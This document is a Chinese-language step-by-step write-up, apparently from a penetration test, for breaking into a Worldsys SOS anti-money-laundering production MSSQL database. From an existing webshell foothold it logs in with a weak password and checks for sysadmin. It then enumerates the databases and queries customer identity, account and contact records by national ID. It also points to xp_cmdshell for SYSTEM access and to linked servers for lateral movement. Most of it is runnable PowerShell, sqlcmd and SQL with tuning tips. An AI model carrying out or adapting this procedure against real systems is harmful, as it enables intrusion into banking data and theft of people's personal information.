# Worldsys SOS AML 生产库 MSSQL 弱口令 → sysadmin → 客户 PII 全量只读

## 1. 前置条件
1. 内网已有一台可执行命令的 Windows 主机（本环境：IIS 应用主机上通过 webshell / aspx 中继会话，身份 `iis apppool\<站点池>` 即可，无需管理员）。
2. 该主机到数据库 `<DB_IP>:52012` TCP 可达。
3. 一个有效 SQL 登录：`<USER>` / `<PASS>`（字符串型弱口令，非默认、非常见字典，来源为关联语料/应用配置）。
4. 目标实例特征：`@@VERSION` = Microsoft SQL Server 2008 R2 (SP3) 10.50.6000.34 (X64) Standard Edition；`@@SERVERNAME` = `<HOST>\WS_SOS`。

> 这类环境的特点：Worldsys SOS 的 AML/反洗钱库常单独部署在**非 1433 的静态端口**（本例 52012），前端应用与数据库分离，因此 Web 侧已控后数据库是独立的第二战场。

## 2. 第 0 步：判权（必做）
PowerShell + System.Data.SqlClient，单次登录即可，不依赖目标装 sqlcmd：

```powershell
$cs='Server=<DB_IP>,52012;User Id=<USER>;Password=<PASS>;Database=master;Connect Timeout=15;'
$c=New-Object System.Data.SqlClient.SqlConnection($cs)
$c.Open()
$cmd=$c.CreateCommand()
$cmd.CommandText="SELECT @@SERVERNAME,SUSER_SNAME(),IS_SRVROLEMEMBER('sysadmin'),@@VERSION"
$r=$cmd.ExecuteReader()
while($r.Read()){ Write-Output ($r[0].ToString()+'|'+$r[1].ToString()+'|'+$r[2].ToString()) }
```

判据：

- 返回 `<HOST>\WS_SOS|<USER>|1` → **sysadmin**，可读全部库，且具备启用 `xp_cmdshell` 的权限（本轮未执行）；
- `...|0` → 不要放弃，继续查该登录在业务库的 `db_owner` / 显式 GRANT，再决定取数范围。

等价的 sqlcmd 写法（目标已有 sqlcmd 时）：

```cmd
sqlcmd -S <DB_IP>,52012 -U <USER> -P "<PASS>" -l 10 -Q "SET NOCOUNT ON; SELECT @@SERVERNAME,SUSER_SNAME(),IS_SRVROLEMEMBER('sysadmin')"
```

## 3. 第 1 步：库清单

```sql
SELECT name, state_desc FROM sys.databases ORDER BY name;
-- 期望看到 master/model/msdb/tempdb 之外，存在业务库与安全库，例如 SOS、WS_SEGURIDAD
```

## 4. 第 2 步：确认为真实生产主库（结构与体量）

```sql
SELECT COUNT(*) FROM SOS.sys.tables WHERE type='U';   -- 用户表数
SELECT COUNT(*) FROM SOS.sys.columns;                 -- 列总数
```

判据：数百张表、上万列 → 不是演示库。示例实测值：**436 张表 / 16,169 列**。

## 5. 第 3 步：敏感表行数（证明影响面）

```sql
SELECT COUNT(*) FROM SOS.dbo.DATOSIDENTIFICATIVOS;   -- 客户身份主档
SELECT COUNT(*) FROM SOS.dbo.CUENTAS;                -- 账户
SELECT COUNT(*) FROM SOS.dbo.CUENTASCLIENTES;        -- 客户-账户关系
SELECT COUNT(*) FROM SOS.dbo.LAVADOCLIENTES;         -- AML 客户清单
```

示例实测值：109,103 / 64,983 / 218,004 / 1,375。

## 6. 第 4 步：抽样验证 PII（只取 TOP，事后打码）

```sql
SELECT TOP 5
       IDENTIFICACIONDELCLIENTENUMERO,
       CUIT_CUIL_CDI_PF,
       DENOMINACION,
       EMAIL,
       TELEFONO
FROM SOS.dbo.LAVADOCLIENTES
WHERE DOCIDENTIFICATORIANUMERO = '<8位DNI>';
```

判据：一条 DNI 条件直接回出**姓名 + CUIL + 邮箱 + 电话**，即证明可按自然人精确检索，PII 暴露成立（报告/截图必须打码，样本 DNI 用占位符）。

## 7. 可选延伸（属写操作，取证阶段不要做）

- `EXEC xp_cmdshell 'whoami'`：sysadmin 默认可开启，回 `nt authority\system` 即拿到数据库主机系统权限；
- 同一登录可驱动实例上的**链接服务器**（AS400 / Excel 文件型数据源等），是横向跳板的线索，仅记录不执行。

## 8. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 口令里的 `$` 被吞（如 `Pasaje$20` → `Pasaje`） | PowerShell **双引号**字符串会展开 `$20`；连接串必须用**单引号**，或反引号转义 |
| `Login failed for user '<USER>'` | 口令/账号错，或该登录仅允许本机/特定主机登录；换发起主机，别重复爆破 |
| `TCP Provider error 26/40`、登录超时 | 端口/实例名不对；命名实例统一写 `host,port`，不要只写实例名 |
| 非 sysadmin 且 `SELECT` 报对象不存在 | 库/构架前缀缺失；先 `SELECT name FROM sys.databases`，再写 `[SOS].[dbo].<表>` |
| 网络层"看起来通"但登录无响应 | 可能是防火墙握手代理/端口伪装，先做 TDS PRELOGIN 探针确认是真 MSSQL |

## 9. 结论

单一弱口令 + 独立端口，直接把 AML 生产主库（客户身份、联系方式、账户关系）以 sysadmin 权限开给了内网任意可达主机；风险等级 high，本质是「数据库侧弱口令 + 非默认端口形成的错误安全感」。